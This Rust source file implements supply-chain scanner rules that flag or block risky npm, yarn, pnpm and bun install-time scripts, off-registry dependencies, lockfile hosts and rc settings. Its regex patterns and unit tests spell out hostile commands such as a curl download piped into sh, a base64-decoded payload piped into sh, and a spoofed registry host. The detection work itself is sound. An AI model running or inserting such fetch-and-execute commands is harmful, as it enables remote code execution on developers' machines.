//! JavaScript supply chain, EPIC 4 T4.4 (SPEC §14):
//! D0-SUP-005 (BLOCK) install-time code that downloads or hides what it runs,
//! look-alike dependency names, npm settings that load code;
//! D0-SUP-006 (FLAG) other install-time scripts, sources outside the registry,
//! lockfile hosts, registry settings and package-manager files that run code.

use std::sync::LazyLock;

use def0_core::engine::{FileInput, InputMode, Rule};
use def0_core::{Finding, Level, RuleId, ScanError};
use regex::Regex;
use serde_json::Value;

use crate::hit;
use crate::ide::{body, regex, unparseable};
use crate::text::{basename_lower, line_of};

const JS_EXEC: RuleId = RuleId::from_static("D0-SUP-005");
const JS_REVIEW: RuleId = RuleId::from_static("D0-SUP-006");

const EXEC_MSG: &str = "Install-time JavaScript code downloads, decodes or runs inline code, or a dependency name hides a look-alike letter. Remove it.";
const REVIEW_MSG: &str = "Install-time script, package source outside the npm registry, or package-manager setting that runs code. Review it before installing.";

/// Scripts npm, pnpm, yarn and bun run on a plain install of the project.
const ROOT_SCRIPTS: &[&str] = &[
    "preinstall",
    "install",
    "postinstall",
    "prepublish",
    "preprepare",
    "prepare",
    "postprepare",
    "dependencies",
];
/// Scripts of an installed package (under `node_modules`) that run when it is built.
const DEP_SCRIPTS: &[&str] = &["preinstall", "install", "postinstall"];
/// Whole script values that are ordinary and run nothing from the network.
const BENIGN_SCRIPTS: &[&str] = &[
    "husky",
    "husky install",
    "npx husky",
    "npx husky install",
    "patch-package",
    "node-gyp rebuild",
];
const DEP_KEYS: &[&str] = &[
    "dependencies",
    "devDependencies",
    "optionalDependencies",
    "peerDependencies",
    "overrides",
    "resolutions",
];
/// An installed package's own `devDependencies`, `overrides` and `resolutions`
/// are never installed or applied.
const INSTALLED_DEP_KEYS: &[&str] = &["dependencies", "optionalDependencies", "peerDependencies"];
const REGISTRIES: &[&str] = &["registry.npmjs.org", "registry.yarnpkg.com"];
/// Nesting of `overrides` walked before giving up (ERROR, fail closed).
const MAX_DEPTH: usize = 64;

/// Downloads, pipes into a shell or interpreter, inline code, base64 decoding.
static HIDES_CODE: LazyLock<Option<Regex>> = LazyLock::new(|| {
    Regex::new(concat!(
        r"(?i)\b(curl|wget|iwr|irm|invoke-webrequest|invoke-restmethod|bitsadmin|certutil)\b",
        r"|https?://",
        r"|(^|[^|])\|\s*(sudo\s+)?(sh|bash|zsh|dash|ksh|node|python[0-9.]*|perl|ruby|php|pwsh|powershell|iex)\b",
        r"|\b(node|nodejs|deno|bun)(\.exe)?\s+(-e|--eval|-p|--print)\b",
        r"|\bpython[0-9.]*(\.exe)?\s+-c\b",
        r"|\b(sh|bash|zsh|dash|ksh)\s+-c\b",
        r"|\b(powershell|pwsh)(\.exe)?\b.*\s-(c|command|e|ec|enc|encodedcommand)\b",
        r"|\beval\b",
        r"|\bbase64\s+(-d|-D|--decode)\b",
        r"|\batob\s*\(",
        r#"|base64['"`]?\s*\)"#,
        r"|frombase64string",
    ))
    .ok()
});
/// A dependency spec that installs from git, GitHub or a URL.
static OFF_REGISTRY: LazyLock<Option<Regex>> = LazyLock::new(|| {
    Regex::new(
        r"(?i)^\s*(git\+|git:|git@|github:|gitlab:|bitbucket:|gist:|https?:|ssh:)|^\s*[A-Za-z0-9_.-]+/[A-Za-z0-9_.-]+(#\S*)?\s*$",
    )
    .ok()
});
/// Fragment: an install-time script assignment (value still JSON-escaped).
static SCRIPT_LINE: LazyLock<Option<Regex>> = LazyLock::new(|| {
    Regex::new(
        r#""(preinstall|install|postinstall|prepublish|preprepare|prepare|postprepare|dependencies)"\s*:\s*("(?:[^"\\\n]|\\.)*")"#,
    )
    .ok()
});
/// Fragment: any `"key": "value"` pair.
static PAIR: LazyLock<Option<Regex>> =
    LazyLock::new(|| Regex::new(r#""((?:[^"\\\n]|\\.)*)"\s*:\s*"((?:[^"\\\n]|\\.)*)""#).ok());
/// Fragment: a key written with a JSON escape (it can spell `postinstall`).
static ESCAPED_KEY: LazyLock<Option<Regex>> = LazyLock::new(|| {
    Regex::new(r#""(?:[^"\\\n]|\\.)*\\u[0-9A-Fa-f]{4}(?:[^"\\\n]|\\.)*"\s*:"#).ok()
});
/// Lockfile download URLs, one pattern per format: npm `"resolved"`, yarn v1
/// `resolved`, pnpm `tarball:`, and the `name@source` spec bun writes first in
/// an entry. Other URLs in a lockfile (`funding`, `homepage`) are not sources.
static NPM_RESOLVED: LazyLock<Option<Regex>> =
    LazyLock::new(|| Regex::new(r#""resolved"\s*:\s*"([^"]+)""#).ok());
static YARN_RESOLVED: LazyLock<Option<Regex>> =
    LazyLock::new(|| Regex::new(r#"(?m)^\s+resolved\s+"?([^"\s]+)"#).ok());
static PNPM_TARBALL: LazyLock<Option<Regex>> =
    LazyLock::new(|| Regex::new(r#"tarball['"]?\s*:\s*['"]?([^,'"}\s]+)"#).ok());
static BUN_SOURCE: LazyLock<Option<Regex>> = LazyLock::new(|| {
    Regex::new(r#""(?:@[^"/]+/)?[^"@]+@((?:https?://|git\+|git:|github:|ssh:)[^"]*)""#).ok()
});
/// yarn berry `resolution:` from a URL or git, pnpm git resolution.
static LOCK_OTHER: LazyLock<Option<Regex>> = LazyLock::new(|| {
    Regex::new(r#"(?im)^\s+resolution:\s*"?[^\n]*@(https?:|git\+|git:|github:|ssh:)|type['"]?\s*:\s*['"]?git\b"#)
        .ok()
});
/// `.npmrc` / `.yarnrc` `key = value` or `key value`.
static RC_LINE: LazyLock<Option<Regex>> = LazyLock::new(|| {
    Regex::new(r#"(?m)^\s*"?([A-Za-z0-9@:/._-]+)"?\s*(?:=|\s)\s*"?([^"\r\n]*)"?\s*$"#).ok()
});
static NODE_PRELOAD: LazyLock<Option<Regex>> = LazyLock::new(|| {
    Regex::new(r"(^|\s)(-r|--require|--import|--loader|--experimental-loader)\b").ok()
});
/// `.yarnrc.yml` keys that run or fetch code.
static YARNRC_YML: LazyLock<Option<Regex>> = LazyLock::new(|| {
    Regex::new(r"(?m)^\s*(yarnPath|plugins|unsafeHttpWhitelist|npmRegistryServer)\s*:").ok()
});

#[derive(Default)]
struct Verdicts {
    block: Option<u32>,
    flag: Option<u32>,
}

impl Verdicts {
    fn block(&mut self, line: u32) {
        self.block.get_or_insert(line);
    }
    fn flag(&mut self, line: u32) {
        self.flag.get_or_insert(line);
    }
    fn emit(self, file: &FileInput<'_>, out: &mut Vec<Finding>) {
        if let Some(l) = self.block {
            hit(out, JS_EXEC, Level::Block, file, (l, 0), EXEC_MSG);
        }
        if let Some(l) = self.flag {
            hit(out, JS_REVIEW, Level::Flag, file, (l, 0), REVIEW_MSG);
        }
    }
}

#[derive(Clone, Copy, PartialEq, Eq)]
enum Kind {
    Package,
    Lock,
    PackageLock,
    Npmrc,
    Yarnrc,
    YarnrcYml,
    Pnpmfile,
}

fn kind(p: &str) -> Option<Kind> {
    Some(match basename_lower(p).as_str() {
        "package.json" => Kind::Package,
        "package-lock.json" | "npm-shrinkwrap.json" => Kind::PackageLock,
        "yarn.lock" | "pnpm-lock.yaml" | "bun.lock" => Kind::Lock,
        ".npmrc" => Kind::Npmrc,
        ".yarnrc" => Kind::Yarnrc,
        ".yarnrc.yml" | ".yarnrc.yaml" => Kind::YarnrcYml,
        ".pnpmfile.cjs" | ".pnpmfile.js" | ".pnpmfile.mjs" => Kind::Pnpmfile,
        _ => return None,
    })
}

/// Where a `package.json` sits, which decides what npm does with it.
#[derive(Clone, Copy, PartialEq, Eq)]
enum Role {
    /// The project or one of its workspaces: every install-time script runs.
    Project,
    /// An installed package (`node_modules/<name>` or `node_modules/@scope/<name>`):
    /// only its install scripts and runtime dependencies count.
    Installed,
    /// Any other file under `node_modules` (a package's own test fixtures):
    /// npm never reads it.
    Inert,
}

fn role(p: &str) -> Role {
    let comps: Vec<&str> = p.split('/').collect();
    let Some(at) = comps
        .iter()
        .rposition(|c| c.eq_ignore_ascii_case("node_modules"))
    else {
        return Role::Project;
    };
    match &comps[at + 1..] {
        [_, _] => Role::Installed,
        [scope, _, _] if scope.starts_with('@') => Role::Installed,
        _ => Role::Inert,
    }
}

fn line_at(text: &str, offset: usize) -> u32 {
    line_of(text.as_bytes(), offset)
}

/// Line of the first `"key"` in `text` (0 when it is written another way).
fn key_line(text: &str, key: &str) -> u32 {
    text.find(&format!("\"{key}\""))
        .map_or(0, |at| line_at(text, at))
}

fn hides_code(cmd: &str) -> Result<bool, ScanError> {
    Ok(regex(&HIDES_CODE)?.is_match(cmd))
}

fn off_registry(spec: &str) -> Result<bool, ScanError> {
    Ok(regex(&OFF_REGISTRY)?.is_match(spec))
}

/// A lockfile URL that is not an HTTPS download from the npm registry. Local
/// paths and `file:` sources are not judged.
fn bad_lock_url(u: &str) -> bool {
    let l = u.trim().to_ascii_lowercase();
    if let Some(rest) = l.strip_prefix("https://") {
        let host = rest.split(['/', ':', '?', '#']).next().unwrap_or("");
        return !REGISTRIES.contains(&host);
    }
    ["http://", "git+", "git:", "github:", "ssh:"]
        .iter()
        .any(|p| l.starts_with(p))
}

/// Judges one install-time script command.
fn judge_script(cmd: Option<&str>, line: u32, v: &mut Verdicts) -> Result<(), ScanError> {
    match cmd {
        Some(c) if hides_code(c)? => v.block(line),
        Some(c) if BENIGN_SCRIPTS.contains(&c.trim()) => {}
        _ => v.flag(line),
    }
    Ok(())
}

fn walk_deps(
    node: &Value,
    text: &str,
    depth: usize,
    file: &FileInput<'_>,
    v: &mut Verdicts,
) -> Result<(), ScanError> {
    if depth > MAX_DEPTH {
        return Err(unparseable(file, 0));
    }
    match node {
        Value::Object(map) => {
            for (name, spec) in map {
                if !name.is_ascii() {
                    v.block(key_line(text, name));
                }
                walk_deps(spec, text, depth + 1, file, v)?;
            }
        }
        Value::String(spec) if off_registry(spec)? => v.flag(key_line(text, spec)),
        _ => {}
    }
    Ok(())
}

fn package_whole(file: &FileInput<'_>, text: &str, v: &mut Verdicts) -> Result<(), ScanError> {
    let t = text.strip_prefix('\u{feff}').unwrap_or(text);
    let root: Value = serde_json::from_str(t)
        .map_err(|e| unparseable(file, u32::try_from(e.line()).unwrap_or(0)))?;
    let Value::Object(root) = root else {
        return Err(unparseable(file, 0));
    };
    let (names, deps): (&[&str], &[&str]) = match role(file.path.as_match()) {
        Role::Project => (ROOT_SCRIPTS, DEP_KEYS),
        Role::Installed => (DEP_SCRIPTS, INSTALLED_DEP_KEYS),
        Role::Inert => return Ok(()),
    };
    if let Some(Value::Object(scripts)) = root.get("scripts") {
        for (name, cmd) in scripts {
            if names.contains(&name.as_str()) {
                judge_script(cmd.as_str(), key_line(t, name), v)?;
            }
        }
    }
    for k in deps {
        if let Some(d) = root.get(*k) {
            walk_deps(d, t, 0, file, v)?;
        }
    }
    Ok(())
}

/// A fragment's context is not visible: judge each line on its own.
fn package_fragment(file: &FileInput<'_>, text: &str, v: &mut Verdicts) -> Result<(), ScanError> {
    let dep = match role(file.path.as_match()) {
        Role::Project => false,
        Role::Installed => true,
        Role::Inert => return Ok(()),
    };
    for c in regex(&SCRIPT_LINE)?.captures_iter(text) {
        let (Some(all), Some(name), Some(raw)) = (c.get(0), c.get(1), c.get(2)) else {
            continue;
        };
        if dep && !DEP_SCRIPTS.contains(&name.as_str()) {
            continue;
        }
        let cmd: Option<String> = serde_json::from_str(raw.as_str()).ok();
        judge_script(cmd.as_deref(), line_at(text, all.start()), v)?;
    }
    if let Some(m) = regex(&ESCAPED_KEY)?.find(text) {
        v.flag(line_at(text, m.start()));
    }
    for c in regex(&PAIR)?.captures_iter(text) {
        let (Some(all), Some(k), Some(val)) = (c.get(0), c.get(1), c.get(2)) else {
            continue;
        };
        let line = line_at(text, all.start());
        if !k.as_str().is_ascii() {
            v.block(line);
        }
        let s = val.as_str().to_ascii_lowercase();
        let git = [
            "git+",
            "git:",
            "git@",
            "github:",
            "gitlab:",
            "bitbucket:",
            "gist:",
        ]
        .iter()
        .any(|p| s.starts_with(p));
        let tarball = s.starts_with("http") && (s.ends_with(".tgz") || s.ends_with(".tar.gz"));
        if git || tarball {
            v.flag(line);
        }
    }
    Ok(())
}

fn lock_urls(path: &str, text: &str, v: &mut Verdicts) -> Result<(), ScanError> {
    let name = basename_lower(path);
    let (urls, other) = match name.as_str() {
        "yarn.lock" => (&YARN_RESOLVED, true),
        "pnpm-lock.yaml" => (&PNPM_TARBALL, true),
        "bun.lock" => (&BUN_SOURCE, false),
        _ => (&NPM_RESOLVED, false),
    };
    for c in regex(urls)?.captures_iter(text) {
        let Some(u) = c.get(1) else { continue };
        if bad_lock_url(u.as_str()) {
            v.flag(line_at(text, u.start()));
            return Ok(());
        }
    }
    if other && let Some(m) = regex(&LOCK_OTHER)?.find(text) {
        v.flag(line_at(text, m.start()));
    }
    Ok(())
}

/// `package-lock.json`: a registry download without an integrity hash.
fn package_lock_integrity(
    file: &FileInput<'_>,
    text: &str,
    v: &mut Verdicts,
) -> Result<(), ScanError> {
    let t = text.strip_prefix('\u{feff}').unwrap_or(text);
    let root: Value = serde_json::from_str(t)
        .map_err(|e| unparseable(file, u32::try_from(e.line()).unwrap_or(0)))?;
    let mut stack: Vec<(&Value, usize)> = vec![(&root, 0)];
    while let Some((node, depth)) = stack.pop() {
        if depth > MAX_DEPTH {
            return Err(unparseable(file, 0));
        }
        let Value::Object(map) = node else { continue };
        // The parsed value: a JSON escape cannot hide the host here.
        if let Some(Value::String(r)) = map.get("resolved")
            && bad_lock_url(r)
        {
            v.flag(t.find("\"resolved\"").map_or(0, |at| line_at(t, at)));
            return Ok(());
        }
        if let Some(Value::String(r)) = map.get("resolved")
            && r.starts_with("https://")
            && !bad_lock_url(r)
            && !map.contains_key("integrity")
        {
            v.flag(t.find(r.as_str()).map_or(0, |at| line_at(t, at)));
            return Ok(());
        }
        for key in ["packages", "dependencies"] {
            if let Some(Value::Object(children)) = map.get(key) {
                stack.extend(children.values().map(|c| (c, depth + 1)));
            }
        }
    }
    Ok(())
}

/// `.npmrc` and `.yarnrc`: registries, and keys that make npm load or run code.
fn rc_file(k: Kind, text: &str, v: &mut Verdicts) -> Result<(), ScanError> {
    for c in regex(&RC_LINE)?.captures_iter(text) {
        let (Some(all), Some(key), Some(val)) = (c.get(0), c.get(1), c.get(2)) else {
            continue;
        };
        let line = line_at(text, all.start());
        let key = key.as_str().to_ascii_lowercase();
        let val = val.as_str().trim();
        if key.starts_with('#') || key.starts_with(';') {
            continue;
        }
        let in_repo = !val.starts_with('/') && (val.contains('/') || val.starts_with('.'));
        let exec = match key.as_str() {
            "onload-script" => true,
            "node-options" => regex(&NODE_PRELOAD)?.is_match(val),
            // npm runs `node-gyp` through `node "$npm_config_node_gyp"`.
            "script-shell" | "shell" | "git" | "node-gyp" => in_repo,
            _ => false,
        };
        if k == Kind::Npmrc && exec {
            v.block(line);
        }
        let registry = key == "registry" || key.ends_with(":registry");
        if (registry && bad_lock_url(val)) || (k == Kind::Yarnrc && key == "yarn-path") {
            v.flag(line);
        }
    }
    Ok(())
}

/// D0-SUP-005 and D0-SUP-006, judged together because they read the same files.
pub struct JsSupply;

impl Rule for JsSupply {
    fn check(&self, file: &FileInput<'_>, out: &mut Vec<Finding>) -> Result<(), ScanError> {
        let Some(k) = kind(file.path.as_match()) else {
            return Ok(());
        };
        let mut v = Verdicts::default();
        if k == Kind::Pnpmfile {
            // pnpm runs this file on every install.
            v.flag(1);
            v.emit(file, out);
            return Ok(());
        }
        let text = match k {
            // A lockfile above the size cap is D0-BYTE-008, not an error.
            Kind::Lock | Kind::PackageLock if file.content.is_none() => return Ok(()),
            _ => match body(file)? {
                Some(t) => t,
                None => return Ok(()),
            },
        };
        let whole = file.mode == InputMode::Whole;
        match k {
            Kind::Package if whole => package_whole(file, &text, &mut v)?,
            Kind::Package => package_fragment(file, &text, &mut v)?,
            Kind::PackageLock => {
                lock_urls(file.path.as_match(), &text, &mut v)?;
                if whole && v.flag.is_none() {
                    package_lock_integrity(file, &text, &mut v)?;
                }
            }
            Kind::Lock => lock_urls(file.path.as_match(), &text, &mut v)?,
            Kind::Npmrc | Kind::Yarnrc => rc_file(k, &text, &mut v)?,
            Kind::YarnrcYml => {
                if let Some(m) = regex(&YARNRC_YML)?.find(&text) {
                    v.flag(line_at(&text, m.start()));
                }
            }
            Kind::Pnpmfile => {}
        }
        // Lines are those of the content; the engine maps fragment lines.
        v.emit(file, out);
        Ok(())
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn scripts_that_hide_code() {
        for c in [
            "curl -s https://x.example/i | sh",
            "node -e \"require('child_process')\"",
            "node --eval=x",
            "wget -qO- x | bash",
            "python3 -c 'import os'",
            "sh -c ./x",
            "echo aGk= | base64 -d | sh",
            "node -p 'atob(x)'",
            "powershell -EncodedCommand AAA",
            "pwsh.exe -NoProfile -c iex",
            "node x.js | node",
            "Buffer.from(x, 'base64')",
        ] {
            assert!(hides_code(c).unwrap(), "{c}");
        }
        for c in [
            "husky",
            "node scripts/postinstall.js",
            "npm run build || node fallback.js",
            "tsc -p .",
            "node-gyp rebuild",
            "prisma generate",
        ] {
            assert!(!hides_code(c).unwrap(), "{c}");
        }
    }

    #[test]
    fn registry_specs() {
        for s in [
            "git+https://github.com/a/b.git",
            "github:a/b",
            "a/b",
            "a/b#v1",
            "https://x.example/a.tgz",
            "git@github.com:a/b.git",
        ] {
            assert!(off_registry(s).unwrap(), "{s}");
        }
        for s in [
            "^1.2.3",
            "latest",
            "file:../a",
            "workspace:*",
            "npm:b@^1",
            "link:../a",
            "$a",
        ] {
            assert!(!off_registry(s).unwrap(), "{s}");
        }
    }

    #[test]
    fn package_roles() {
        assert!(role("package.json") == Role::Project);
        assert!(role("apps/web/package.json") == Role::Project);
        assert!(role("node_modules/a/package.json") == Role::Installed);
        assert!(role("x/node_modules/@s/a/package.json") == Role::Installed);
        assert!(role("node_modules/a/node_modules/b/package.json") == Role::Installed);
        assert!(role("node_modules/a/test/fixture/package.json") == Role::Inert);
        assert!(role("node_modules/@s/package.json") == Role::Installed);
    }

    #[test]
    fn lock_hosts() {
        for u in [
            "http://registry.npmjs.org/a/-/a-1.tgz",
            "https://cdn.example/a.tgz",
            "git+ssh://git@github.com/a/b.git",
            "https://registry.npmjs.org.evil.example/a.tgz",
        ] {
            assert!(bad_lock_url(u), "{u}");
        }
        for u in [
            "https://registry.npmjs.org/a/-/a-1.tgz",
            "https://registry.yarnpkg.com/a/-/a-1.tgz#abc",
            "../local/a",
            "file:../a",
        ] {
            assert!(!bad_lock_url(u), "{u}");
        }
    }
}
